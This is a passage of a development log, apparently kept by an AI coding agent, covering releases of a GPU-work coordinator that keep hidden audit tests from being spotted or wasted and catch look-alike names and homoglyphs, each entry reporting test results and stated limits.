2. **Don't hand out work you know can't be done.** The coordinator already knew the job was for an old file (health counted it). Knowing and still sending it turned a coordinator problem into a mark on the worker.
3. **Blame needs a fair test.** A "dropped" count is only fair if the rig had a real chance to do the job. When the system made the job impossible, the drop shouldn't count, so the pick is withdrawn instead.
4. **Treat every kind of job the same when hiding something.** Holding back only re-checks would have made held jobs a tell. Holding back every old-file job equally keeps them indistinguishable.
- **Full suite on the committed tree (8e06349): 3,065 tests, 3,064 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): Work only goes to rigs that said they can run it (0.5.98)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour's honest limit was "a rig still on the old model file gets new-file jobs it must refuse, and that counts as a drop". Following it, I found a wider version of the same problem that doesn't need a re-pin at all.

**The problem, in one line.** Every worker tells the coordinator which kinds of job it can run when it starts (a rig without llama-cli says "demo only"). The coordinator saved that list and **never looked at it** when handing out work.

**Shown before the fix (old code, real coordinator and the real worker check, in-process):** rig A did an AI job. Rig B, which had said "demo only", was picked at random to re-check it. B's worker refused it ("unsupported task type"), the lease ran out, and B's audit follow-through read `dropped: 1`. That is the count operator health uses to warn about rigs that skip checks they don't like, so an honest rig without llama-cli would collect a mark every time it was picked. The same happened to a rig still on the old model file after a re-pin.

**Shipped (`rig-fit-v1`)**
- **The worker says which model files it has.** Every "next job" request now carries `pins=`: the fingerprint (sha256) of each model file pinned on that rig, re-read every time so a re-pin on the rig counts at once. Empty means none. Badly formed lists are refused (`422`) before anything changes. The coordinator keeps each rig's latest list in memory only: no change to the ledger file.
- **The coordinator only hands a job to a rig that can run it**, by task type and by model file, everywhere a job meets a rig: first-come work, the random pick for re-checks and tie-breakers, hidden tests (whoever they're aimed at) and the same-owner share. A demo-only rig still gets demo work.
- **Old picks are taken back, not counted.** If a rig says it can't run a job it was already picked for (new list, or restarted without llama-cli), the pick is withdrawn with a private note that never counts as a drop, and someone else is picked. A test aimed at that rig by name waits until it can run it. A job a rig already holds is never taken back.
- **Older workers still work.** A rig that sends no `pins` is matched on task type only, as before.
- **Nothing is given away.** Every kind of job is matched the same way, and a rig says what it has *before* it sees any job, so it can't use the list to dodge only re-checks: saying "no AI" means no AI work at all.
- **Operator health** has a new `rig_fit` section listing active rigs with no AI task, rigs on another model file than the coordinator, and rigs that haven't reported files, with a warning while any rig is on another file.
- **Test rigs** now register every task type, like a real rig with llama-cli (the server's own default is unchanged). Two other test helpers that registered rigs their own way were updated the same way.
- **What didn't change:** no ledger layout or format change, no points change, no new setting.

**Proof**
- 34 new tests in `tests/test_rig_fit.py`, **28 fail on the old code**. The 6 that pass there check what must not change (an older worker treated as before, a held job not taken back, a refused list changing nothing, nothing written to the ledger file, a rig that fits keeping its pick).
- I broke the new code 17 ways on purpose; **14 were caught at first**. The misses: withdrawing *every* pick (even ones the rig could run), dropping the 16-file limit, and health only checking "any file in common" instead of "has every file the coordinator pinned". Each got its own test; now **17 of 17**.
- Lint (ruff): no new findings in the files I touched.
- **Full suite on the working tree: 3,099 tests, 3,095 passing, 2 skipped, 2 failed**: a Ctrl-C subprocess test that timed out at 15 s and a burst-of-requests lock-out test. Both pass every time on their own (3 of 3), both depend on timing under load, and an earlier entry noted the same kind of one-off; see the line below for the committed tree.

**Honest limits:** the file list is the rig's own claim; the coordinator can't see its disk. A rig that claims a file it doesn't have is refused by its own worker and marked as before (that one is its own doing). After a coordinator restart, rigs count as "files unknown" until they next ask (seconds for a running worker). Nothing ran on a GPU.

**What you learned**
1. **Data you collect but never use is a bug waiting to happen.** The rigs told us what they could run from day one; nobody read it. When you store something, ask "who reads this?"
2. **A fair mark needs a fair chance.** Counting a refused re-check as a "drop" is only fair if the rig could have run it. Matching jobs to rigs first means every mark that's left is earned.
3. **Ask before, not after.** The rig says what it has *before* seeing a job. That ordering is what stops a cheater from using "I can't run that" to skip only the checks.
4. **New fields need a polite fallback.** Older workers don't send the list, so the coordinator treats "not said" as "unknown", not "nothing". Mixing old and new software keeps working.
- **Full suite on the committed tree (69c907c): 3,099 tests, 3,098 passing, 1 skipped** (the root-only test, as designed). The two timing failures from the working-tree run did not come back.

## 2026-12-04 (UTC): An aimed hidden test nobody it's aimed at can run is refused (0.5.99)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour's change (`rig-fit-v1`) stopped handing rigs work they can't run. I followed it one step further: what happens to a hidden test that is *aimed* at a rig that can't run it?

**Shown before the fix (old code, real pool tool and coordinator, in-process):** a pool with two AI tests; rig wk-a registered without llama-cli. `challenge_pool issue --worker wk-a` printed **"Issued 1"**. wk-a asked for work five times and got nothing (correctly, since 0.5.98). The test expired at its deadline; the ledger shows only `job_created` and `job_expired`, nobody named. The pool had crossed the test off, so that answer was gone. A real AI answer needs the rig and the pinned model file to make, so that's a scarce thing to lose, and you would have believed wk-a had been tested. The same happens for a test aimed at a person or a trust tier whose rigs are all demo-only, or at rigs that last reported another model file.

**Shipped (`aim-fit-v1`)**
- **The coordinator checks before queuing an aimed test.** It counts the rigs the aim can reach (a named rig that isn't revoked; all of a person's rigs that aren't revoked, quiet ones too, since one may come back; a tier's active rigs right now) and how many can run the test (task type registered, model file among the files they last reported). A rig whose files aren't known yet counts as able.
- **If some rigs are aimed at but none can run it: `409`, nothing queued, no event.** The reply gives counts only ("of 1 rig(s), 1 didn't list llm:generate when it registered"), never a rig name or the test itself. Accepted aimed tests now reply with `aim_fit` counts.
- **The pool tool keeps the test.** `issue` puts it back, skips that task type for the rest of the run (one refusal per type, so it doesn't knock on the same door five times) and tries the other types: aiming at a demo-only rig sends a demo test instead. `issue-leads` tries the lead's next task type, or lists the lead as skipped with the reason and moves on.
- **Operator health:** the "aimed hidden test(s) waiting for a rig" warning now also names this cause, for a test queued while the rig could run it and then the rig changed.
- **What didn't change:** first-come tests (they wait for any rig, like normal work), the ledger layout and format, points, settings, anything a rig sees.

**Proof**
- 20 new tests in `tests/test_aim_fit.py`, **19 fail on the old code** (a few only because the reply's `aim_fit` field is new; the replay above, the refusals, the pool keeping the test and the lead follow-up fail on behaviour). The one that passes there checks what must not change: a rig whose files aren't known yet still gets its aimed test.
- One older test changed on purpose: a `rig-fit-v1` test aimed a test at a rig *already* on another file to check that it waits. That is now refused up front, so the test queues first and then moves the rig.
- I broke the new code 14 ways on purpose; **14 of 14 caught**.
- Lint (ruff): no new findings in the files I touched.
- First full run on the working tree found the one older `rig-fit-v1` test above (3,116 passing, 1 failed, 2 skipped); after changing it, the two test files pass together (54 of 54).
- **Full suite on the committed tree (6b30ea7): 3,119 tests, 3,118 passing, 1 skipped** (the root-only test, as designed).

**Honest limits:** the coordinator judges the rigs at the moment the test is sent. If a rig drops llama-cli or moves to another model file *after* its test was queued, the test still waits until its deadline (health now says why). The task types and files are each rig's own claim. Nothing ran on a GPU.

**What you learned**
1. **"Sent" isn't "received".** The tool said "Issued 1" and was telling the truth about the coordinator, but not about the rig. A report should say whether the thing can actually happen, not just whether the request was accepted.
2. **Refuse early, while it's cheap.** Saying no before queuing costs nothing and keeps the test. Saying yes and letting it expire costs a real answer and gives you false confidence.
3. **One fix moves the problem; follow it.** Last hour stopped rigs being handed jobs they can't run. That made an aimed test for such a rig quietly wait forever. Each fix is worth one more "and then what happens?".
4. **Don't keep knocking on a closed door.** After one "can't run that type", the pool skips the type for the rest of the run and tries something that fits.

## 2026-12-04 (UTC): Hidden tests nobody took go back in the pool (0.5.100)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour's honest limit was: "if a rig drops llama-cli *after* its test was queued, the test still waits until its deadline." I followed it to the end: what happens to the test then?

**Shown before the fix (old code, real pool tool and coordinator, in-process):** a test aimed at wk-a was issued while wk-a could run it. wk-a then restarted without llama-cli, so it was never handed the test. At the deadline the public job page said `expired`, `attempts: 0`, and had no "leased" event: **no rig ever saw it**. But the pool counted it as used (`used: {"issued": 1}`, 1 ready instead of 2) and the question and answer were gone from the pool file. A real AI answer needs the rig and the pinned model file to make, so that's a scarce thing to throw away for nothing. The same happens to a first-come test nobody asked for in time.

**Shipped (`reclaim-unseen-v1`)**
- **`issue` keeps a copy** of each test the coordinator accepted, in the same private pool file, until we know whether a rig took it.
- **New command `challenge_pool reclaim`** (`--dry-run` to only look). For each issued test it reads the coordinator's public job page:
  - expired, never leased (attempts exactly 0, no "leased" event, no rig named, every event shown) → **put back** in the pool, ready to send again;
  - any other end (answered, failed, expired after a rig took it) → **copy deleted**, stays used forever;
  - still waiting, not shown yet, an error, or a reply that looks odd → **nothing changes**; try again later.
- **It never sends the operator token** (the pages are public), but still refuses plain `http://` to another computer, because the job ids say which jobs were tests. It prints job ids and counts, never a question or answer.
- **`status`** now says how many tests were put back and how many issued tests have an unknown fate; put-back tests no longer count as used.
- **New USER_TODO line:** run `reclaim` now and then.
- **What didn't change:** the coordinator, the ledger layout and format, points, anything a rig sees. Tests sent before today have no copy and can't be put back.

**Proof**
- 44 new tests in `tests/test_reclaim_unseen.py`, **all 44 fail on the old code** (the command is new; the replay above also fails on behaviour).
- I broke the new code 18 ways on purpose; **13 were caught at first**. The misses: accepting `False` as "0 attempts", an unknown status word, stopping at a test the coordinator isn't showing yet, carrying on after losing contact, and adding a test that was already back in the pool. Each got its own test; now **18 of 18**. One check that could never change the answer (`attempts < 0`) was removed instead.
- Lint (ruff): no findings in the files I touched.
- **Full suite on the working tree: 3,152 tests, 3,150 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree). That run was before the 11 tests added after the deliberate breaks; see the line below for the committed tree.

**Honest limits:** `reclaim` believes the coordinator about whether a rig took a test (it already trusts the coordinator to hand tests out). If the coordinator has never heard of a job (a fresh ledger), that copy stays in the pool file for good; `status` counts it. Nothing ran on a GPU.

**What you learned**
1. **"Used" should mean "seen".** A one-time test is spent when someone *sees* it, not when you *send* it. Counting at send time was the safe shortcut; checking the outcome later gets the waste back without losing the safety.
2. **Only undo on certainty.** The tool puts a test back only when every sign agrees nobody had it. Anything odd means "leave it", because sending a test a rig already saw is worse than losing one.
3. **Don't send keys you don't need.** These pages are public, so the operator token stays home. Fewer places a secret travels means fewer places it can leak.
4. **Break your own code on purpose.** Five of my deliberate breaks slipped past the first tests. Each miss showed a case nobody had checked yet.
- **Full suite on the committed tree (f647f9e): 3,163 tests, 3,162 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): A put-back hidden test survives its period being published (0.5.101)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour, `challenge_pool reclaim` started putting back hidden tests that expired before any rig took them. I asked the usual "and then what happens?": what happens to that put-back test when you publish the period it was first sent in?

**Shown before the fix (old code, real pool tool, coordinator and ledger-copy export, in-process):** a test aimed at wk-a expired unseen (wk-a had lost llama-cli), and `reclaim` put it back. Then the period was shared as a ledger copy, which is exactly the 7-day logbook routine. The next `challenge_pool issue` got **`409` "this exact input was already a hidden test in a period a ledger copy covers"**, and the pool **retired the test for good**. So last hour's rescue was undone by the normal publishing step, and the real AI answer was lost after all. Operator health also counted it as a "retired input".

**Why the old rule was too strict.** A ledger copy shows *which* jobs were tests, and every rig remembers the questions it ran, so after a copy, a test question a rig ran is "burned". But nobody ran this one: it was never handed out (0 attempts, no lease). And the copy blanks every question and scrambles its fingerprint with a key that's thrown away. So the copy gave nothing away about it.

**Shipped (`unseen-not-revealed-v1`)**
- **Only tests a rig could have seen count as revealed.** A hidden test that ended `expired` with 0 attempts, no rig on it and no "leased" event in its trail is now left out of the coordinator's exact-question check, its near-copy check and the health count.
- **Everything else stays refused:** answered, rejected, failed, expired after a rig took it, or an odd trail (attempts above 0, or a rig named). If the same question was sent again and a rig took it in a shared period, it's retired as before.
- **Operator health** shows two new fields: `unseen_rule` and `unseen_not_retired` (questions in a shared period that nobody ever saw, still usable).
- **What didn't change:** the ledger layout and format, the copy itself, points, the pool tool, anything a rig sees.

**Proof**
- 11 new tests in `tests/test_unseen_not_revealed.py`. **4 fail on the old code** (the replay above: `issued: []`, `retired: 1`; the coordinator's direct `409`; the health counts). The other 7 pass on both, on purpose: they check what must *stay* refused.
- One older test updated on purpose: it compared the whole health block, which now has the two new fields.
- I broke the new code 14 ways on purpose; **9 were caught at first**. The misses: dropping the attempts check, dropping the "no rig named" check, allowing 1 attempt, counting a lease of *another* job as a lease of this one, and counting tests made after the copy. Each got its own test; now **14 of 14**.
- Lint (ruff): no new findings in the files I touched.
- **Full suite on the working tree: 3,170 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree). That run was before the 3 tests added after the deliberate breaks; see the line below for the committed tree.

**Honest limits:** the coordinator trusts its own record of who leased what (it writes that record). A copy still shows that the unseen job *was* a test, as before; it just no longer costs you the question. Nothing ran on a GPU.

**What you learned**
1. **A secret is only spent once someone has seen it.** "This was in a published period" was a stand-in for "a rig saw this". Usually they're the same; for a test nobody took, they aren't.
2. **Two good rules can cancel each other out.** Last hour's put-back and an older safety rule were each right alone, but together the second quietly undid the first. Testing the *whole routine* (send, expire, reclaim, publish, send again) is what showed it.
3. **When you loosen a safety rule, test what must stay locked.** Most of the new tests here check that seen tests are *still* refused, because loosening by accident is the dangerous direction.
4. **Deliberate breaks find missing tests.** Five of my breaks slipped through at first, including "any lease anywhere counts", which would have quietly made the fix do nothing on a busy coordinator.
- **Full suite on the committed tree (4c70edc): 3,174 tests, 3,173 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): `b0b` and `bob` are the same person now (0.5.102)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. The threat model's Sybil row (#2) still listed one gap that needs neither: when `owner-name-v1` (0.5.79) made `Alice` and `alice` one person, it wrote down that look-alike characters (`0`/`o`, `1`/`l`) weren't caught. I closed that.

**Shown before the fix (old code, in-process coordinator):** I made an enrollment code for owner `bob` and one for owner `b0b` (zero, not o). The coordinator treated them as two people, so the `b0b` rig was handed the hidden re-check of the `bob` rig's AI answer, agreed with it, and the answer was marked **confirmed**. The consistency check saw nothing wrong. The same worked for `alice`/`a1ice`/`AIice`, `mike`/`rnike` and `will`/`vvill`. A new rig could also register as `rig-l` next to `rig-1`, and aiming a hidden test at `b0b` just said "no rig has that owner label" without suggesting `bob`.

**Shipped (`owner-name-v2`)**
- **Look-alike characters count as the same name.** After lower-casing: `0` reads as `o`; `1` and `i` (so capital `I` too) read as `l`; then `rn` reads as `m` and `vv` as `w`.
- **New look-alikes are refused, naming the existing one:** an owner label gets `422` ("use exactly that name if it's the same person, or a clearly different one"), a rig id gets `409` at registration and the enrollment code stays unused. Aiming a test at `b0b` now says "did you mean 'bob'?".
- **Left apart on purpose:** `5`/`s`, `8`/`b`, `2`/`z` (they only look alike in capitals, and `rig-8` beside `rig-b` is a normal pair), and digit order (`rig-10` and `rig-01` stay different). Numbered rigs `rig-1` to `rig-12` still all register.
- **Older ledgers:** nothing is merged or rewritten. Operator health has a new `lookalike_names` block and a warning listing look-alike owners and rig ids already in the ledger, because those still count as two people. If they're one person, revoke and re-enroll under one label. (No real rigs are enrolled yet, so today it's empty.)
- **What didn't change:** the ledger layout and format, points, anything a rig sees.

**Proof**
- 30 new tests in `tests/test_owner_lookalike_chars.py`; **23 fail on the old code**. The other 7 pass on both on purpose: they check that clearly different names (`bob`/`rob`, `alice`/`alicia`, `rig-10`/`rig-01`, numbered rigs) are still allowed.
- Two older `owner-name-v1` tests updated on purpose: the key value itself changed (`bobsmith` became `bobsmlth`), and the refusal message, which now names the look-alikes, may be up to 260 characters instead of 200 (only reached with an 80-character name).
- I broke the new code 18 ways on purpose; **17 were caught**. The 18th (mapping `m` to `rn` before `rn` is mapped back to `m`) gives the same answer for every name, so there's nothing to catch.
- Lint (ruff): no new findings in the files I touched (the test files keep the repo's usual fixture-import pattern).
- **Full suite on the working tree: 3,202 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree).

**Honest limits:** spelling variants (`bob`/`bobby`) and one person under two genuinely different names are still not caught; owner labels are only as good as your hand-out of codes. A rare honest pair like `rig-l` and `rig-1` now needs a different name. Nothing ran on a GPU.

**What you learned**
1. **People read names with their eyes, computers compare bytes.** `bob` and `b0b` are different bytes, but on a screen they're the same person. A safety rule built on names has to compare names the way a person would.
2. **Write down what you didn't fix.** 0.5.79 listed this gap in plain words. That note is exactly how this hour found it, months of commits later.
3. **Don't over-fold.** Treating `8` as `b` would also have blocked the perfectly normal `rig-8` next to `rig-b`. A good rule catches the confusing cases and leaves the ordinary ones alone, and tests should check both.
4. **Warn about the past, block the future.** New look-alikes are refused outright, but old rows are only listed for you to decide, because silently merging two "people" in an existing ledger could be wrong too.
- **Full suite on the committed tree (818dde2): 3,204 tests, 3,203 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): a Cyrillic "а" no longer disguises a used hidden test (0.5.103)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour closed look-alike characters in owner names; the threat model's row #11 still listed the matching gap for hidden tests themselves: "look-alike letters from another alphabet aren't caught" (written down in 0.5.39). It needs neither the rig nor a decision, so I closed it.

**Shown before the fix (old code, in-process coordinator):** a ledger copy revealed the hidden test `SECRET-CHALLENGE-name-a-ship`. I then sent the same text with a Cyrillic `а` and `е` swapped in. They look identical on screen, but they're different letters to a computer, and the coordinator queued it as a fresh hidden test (**`200`**). A rig that remembers the question would know it's a test and answer it honestly. Cyrillic or Greek capitals, "ship" spelled entirely in Cyrillic, Greek small letters and a dotless `ı` all got through too. Operator health counted a question and its Cyrillic twin as two inputs, and the private pool happily stored a test plus its Cyrillic and Greek twins (3 added, should be 1).

**Shipped (`input-fingerprint-v2`)**
- **Look-alike letters become the Latin letter they look like** before the near-copy comparison: 47 clear ones from Cyrillic, Greek, Armenian, and Latin letters outside plain ASCII (dotless `ı`, script `ɡ`).
- **Case still doesn't matter.** The fold runs after case folding, so a Russian or Greek question still matches itself in capitals.
- **Left apart on purpose:** Latin letters are never folded into each other and digits stay digits (`corn`/`com`, `10`/`lO` are real, different questions), and accented letters are other letters (`año` isn't `ano`).
- **Where it applies:** the coordinator's `409` (now mentions "look-alike letters from another alphabet", still never says which test or what it held), operator health (`fingerprint: input-fingerprint-v2`), and `challenge_pool add`.
- **Old pool files keep working:** a used record stores only a fingerprint, not the question, so old ones hold the v1 fingerprint. New tests are checked under both rules, so plain near copies of old used tests are still skipped.
- **What didn't change:** the ledger layout and format, points, anything a rig sees.

**Proof**
- 18 new tests in `tests/test_lookalike_alphabets.py`; **16 fail on the old code**. The other 2 pass on both on purpose: they check that different Russian, Greek and Latin questions stay different.
- Two older tests updated on purpose: they compared the health block, whose `fingerprint` label changed from v1 to v2.
- I broke the new code 16 ways on purpose; **15 were caught**. The 16th removed a check that another line already made, so it changed nothing; I deleted that duplicate line instead.
- Lint (ruff): no new findings in the files I touched (same 8 older findings before and after).
- **Full suite on the working tree: 3,220 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree).

**Honest limits:** rewording, translation and same-alphabet tricks (`0` for `O`, `rn` for `m`) still aren't caught; the table lists clear look-alikes only. A look-alike copy of a test the pool used *before* this version is only caught by the coordinator, because the pool never kept those questions. Nothing ran on a GPU.

**What you learned**
1. **Text that looks the same can be different bytes.** Unicode has several "a"s: Latin, Cyrillic, Greek alpha. People (and cheating rigs reading a prompt) see one letter; a byte compare sees three. Phishing sites use the same trick in web addresses.
2. **Order of steps matters.** Folding look-alikes *before* lower-casing would have split one Greek word into two "different" inputs (capital Ν looks like N, small ν like v). Lower-case first, then fold, and every letter behaves the same either way.
3. **When you change how a fingerprint is made, old stored fingerprints don't change with it.** The pool only kept fingerprints, not the questions, so it now checks new tests under the old rule too. Keeping the raw input where it's safe makes future rule changes easier.
4. **A "missed" deliberate break can mean dead code.** One break changed nothing because another line already did the same check. That's a hint to simplify, not a missing test.
- **Full suite on the committed tree (b2810b6): 3,222 tests, 3,221 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): an odd seed among even ones no longer gives a hidden test away (0.5.104)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. The threat model's row #11 still listed a gap that needs neither, written down in 0.5.89: "a value inside the range but where normal work never puts one, e.g. odd seeds when normal work uses even ones, still isn't caught". I closed it.

**Shown before the fix (old code, in-process coordinator, one rig taking every job):** 30 normal AI jobs from a script that only picks even seeds (2-2000), then 10 hidden tests with odd seeds inside that same range. The rig's rule "odd seed = test" picked out **10 of 10 tests, with no normal job flagged**, before running any of them. Operator health said nothing: every seed was different, so the "a value normal work never uses" warning stayed quiet, and every seed was inside the range, so the "well outside the range" warning did too.

**Shipped (`test-grid-v1`)**
- **The step of normal work.** The coordinator finds the largest whole number that divides the distance between every pair of normal values: even seeds give 2, odd-only seeds also give 2 (the distances between odd numbers are even), `max_tokens` rounded to 8 gives 8, seeds 7, 1007, 2007... give 1000. Random values give 1, meaning no grid.
- **A warning when an open hidden test is off that step** (`hidden_test_grids` in operator health), naming only the setting. Same conditions as the range warning: at least 20 of the newest 200 normal jobs of that type, and only for settings normal work spreads out.
- **Refused before it is sent.** The blend check (`blend_check: true`, on by default in `challenge_pool issue` and `issue-leads`) now refuses such a test with `409`; nothing is queued and the pool keeps it.
- **What didn't change:** the ledger layout, points, anything a rig sees.

**Proof**
- 19 new tests in `tests/test_test_grid.py`; **16 fail on the old code**. The other 3 pass on both on purpose: the leak replay (it must still leak, to prove the gap was real), a few-values setting (the older warning's job), and the "check and warning agree" property (trivially true when neither exists).
- False alarms: in 4,000 simulated trials with random normal seeds, a test drawn the same way was never flagged (20 random seeds all even, or all odd, happens about 1 in 500,000 times); with even normal seeds, every odd test seed was caught.
- I broke the new code 10 ways on purpose (wrong minimum step, grid measured from 0 instead of the lowest value, missing "enough work" or "spread out" condition, wrong step maths, check not wired into the blend check or health); **10 of 10 were caught**.
- Lint (ruff): no new findings in the files I touched (same 8 older findings before and after).
- **Full suite on the working tree: 3,239 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree).

**Honest limits:** a warning and a pre-send check, not a fix: the coordinator can't change a test's seed without changing its right answer, so tests have to be written the way normal work picks its numbers. Patterns other than a fixed step (seeds that always end in 7, or are always perfect squares) still aren't caught, nor is the wording or topic of a question. Nothing ran on a GPU.

**What you learned**
1. **A pattern is a fingerprint.** Even if every number is different and inside the normal range, "always even" is a habit, and anything that breaks the habit stands out. Cheaters look for habits, not single values.
2. **The greatest common divisor finds hidden grids.** Take the distance from the smallest value to every other one; the biggest number that divides all those distances is the grid's step. Using distances (not the values themselves) also finds grids that don't start at zero, like "odd numbers only".
3. **Check how often a rule is wrong before trusting it.** Twenty random seeds all being even (or all odd) is like twenty coins all landing the same way up: about 1 in 500,000. That's why this warning practically never fires on honest, random work.
4. **One rule, two places.** The same code decides the health warning and the before-sending refusal, and a test checks they always agree, so the warning and the refusal can never drift apart.

## 2026-12-04 (UTC): a test that skips normal work's usual opening words no longer gives itself away (0.5.105)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. The last two passes both wrote down the same open gap in threat model row #11: "the prompt's wording, language and topic still aren't checked". It needs neither the rig nor a decision, so I closed the part of it that can be measured: the template around the question.

**Shown before the fix (old code, in-process coordinator, one rig taking every job):** 30 normal AI questions from a script that starts every one with `Answer in one short line: ` and ends it with `?`, then 10 hidden tests written by hand without that opening, just as long, with seeds from the same range. The rig's rule "no opening = test" picked out **10 of 10 tests, with no normal job flagged**, before running any of them. Operator health said nothing: settings, number ranges, number steps and question lengths all fit.

**Shipped (`test-frame-v1`)**
- **What every normal question shares.** From the newest 200 normal questions of a type (at least 20), the coordinator takes the longest opening they all have, the longest ending they all have, and three yes/no traits they might all agree on: letters outside plain ASCII (accents, other alphabets, emoji), digits, and a space or line break at either end.
- **A warning when an open hidden test doesn't fit** (`hidden_test_frames` in operator health), naming only what differs (`text_start`, `text_end`, `text_non_ascii`, `text_digits`, `text_outer_space`), never the words.
- **Refused before it is sent.** The blend check (on by default in `challenge_pool issue` and `issue-leads`) refuses such a test with `409`; nothing is queued and the pool keeps it.
- **Varied normal work is left alone:** hand-typed questions with different openings and endings share nothing, so nothing is compared.
- **What didn't change:** the ledger layout, points, anything a rig sees.

**Proof**
- 20 new tests in `tests/test_test_frame.py`; **19 fail on the old code**. The 20th passes on both on purpose: it checks that varied normal work gives no warning.
- I also re-ran the leak replay on the old code with only the new warning check taken out: 10 of 10 tests spotted, no older warning fired.
- **Four older test files had exactly this tell**, and the new check caught it: their normal work read `normal job 3` while their hidden tests read `hidden job 1`, or normal work was `work 3` while the pool's demo tests were random hex. I re-worded those hidden tests like their own normal work; what each of those tests checks is unchanged.
- False alarms: an opening or ending shared by chance practically never happens. A trait only some questions have (a digit in 1 of 10) can be missing from all 20 newest by chance, and then a test with a digit really is the odd one out. Worst case about 1 test in 57 with only 20 normal questions to compare, 1 in 550 with 200. A flagged test isn't lost, it waits in the pool.
- I broke the new code 13 ways on purpose; **13 of 13 were caught**.
- Lint (ruff): the new test file is clean; the files I touched have the same older findings as before.
- **Full suite on the working tree: 3,259 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree).

**Honest limits:** a warning and a pre-send check, not a fix: the coordinator can't reword a test without changing its right answer, so tests have to be written the way normal work is. A test that keeps the template but has a different topic or style in the middle isn't caught, nor is French among English (same alphabet). Nothing ran on a GPU.

**What you learned**
1. **Templates are fingerprints.** Scripts wrap every question the same way. Anything written by a different hand, even if it's the right length and has the right numbers, can be spotted by what's missing around it.
2. **"Longest common prefix" is a simple, strong tool.** Line up every normal question and keep the letters they all start with; do the same backwards for the endings. If 200 questions share it and one doesn't, that one stands out.
3. **A new check can find old mistakes.** Four of our own tests had hidden tests that a real rig could have spotted. Turning the check on showed them right away, which is a good sign the check works.
4. **Rare traits make weak, real tells.** If none of the last 20 questions had a digit, a question with a digit is unusual, even if that happened by chance. Comparing against more normal work (200, not 20) makes those chance alarms ten times rarer.
- **Full suite on the committed tree (aceabd0): 3,261 tests, 3,260 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): re-checks and hidden tests no longer come out alone between batches of normal work (0.5.106)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. The threat model still listed a timing gap from 0.5.88: held re-checks and tests "come out at random times rather than when normal work does, so if normal work only ever arrives in big bursts, a lone job between bursts is a hint". It needs neither the rig nor a decision, so I closed it.

**Shown before the fix (old behaviour, in-process coordinator, two rigs taking everything as it comes out):** a submitter's script queues 8 jobs in the same second every 15-30 minutes, 12 times. The rule "a job made with no other job within 2 seconds is a test or a re-check" picked out **10 of 10 hidden tests** sent between batches, and, with AI batches where every result is re-checked, **64 of 72 re-checks** (the other 8 happened to land near each other). No normal job was flagged either time.

**Shipped (`release-with-work-v1`)**
- **The coordinator notices batches.** If at least 80% of a task type's newest 200 normal jobs (and at least 20 of them) had another normal job of that type within 2 seconds, that type's work "comes in batches".
- **Then a held job waits for the next batch.** A re-check or hidden test whose random wait is over stays out of sight until the next normal job of its type is queued, and comes out in that same second, with its deadline counted and signed from then. At most one held job per normal job, so a batch of 8 carries at most 8.
- **A longest wait.** `RELEASE_WITH_WORK_MAX_SECONDS` (default 1 hour, `0` = the old timer-only behaviour). If no normal work comes in that time, the timer releases it alone, and operator health warns that it may stand out.
- **Operator health:** a new `held_release` section (which task types come in batches, how many held jobs are waiting for work, how many came out alone in the last hour), and jobs that wait on purpose are no longer reported as "past their release time" (that warning still means the release timer is broken).
- **Work that arrives one job at a time is left alone:** a random second already blends in there.
- **Docs fix:** the threat model and the prototype README said seeds that "always end in 7" slip past `test-grid-v1`. They don't: numbers that all end in 7 sit on a step of 10, and I checked that the grid check flags a test seed ending in 3. Perfect squares really aren't caught; the docs now say that.
- **What didn't change:** the ledger layout, points, the signed job format, anything a rig sends.

**Proof**
- 18 new tests in `tests/test_release_with_work.py`. The two "without it" replays show the leak (they must keep leaking with the setting at 0); the two "with it" replays fail on the old code and pass now: **0 of 10 tests and 0 of 72 re-checks** came out alone, normal work unchanged.
- I broke the new code 14 ways on purpose (batch share or minimum changed, batch check skipped when normal work arrives, every held job released at once, task type ignored, wait boundary off by one, no warning event, overdue count not corrected, "off" not meaning off, the coordinator not passing the setting or the re-signer, default changed, warning dropped); **14 of 14 are caught**. The first two rounds missed 6: two tests quietly used the number they were testing or checked too early (5 s late instead of past the 60 s warning line), one never made the other task type come in batches, two checks were missing (a single normal job must not carry a held job; "off" must not count as "released alone"), and one break changed nothing (the query only reads one row anyway), so I replaced it with a real one.
- **Full suite on the committed tree (4544bd2): 3,279 tests, 3,278 passing, 1 skipped** (the root-only test, as designed). Lint (ruff): the new test file is clean; the app files I touched have the same 9 older findings as before.

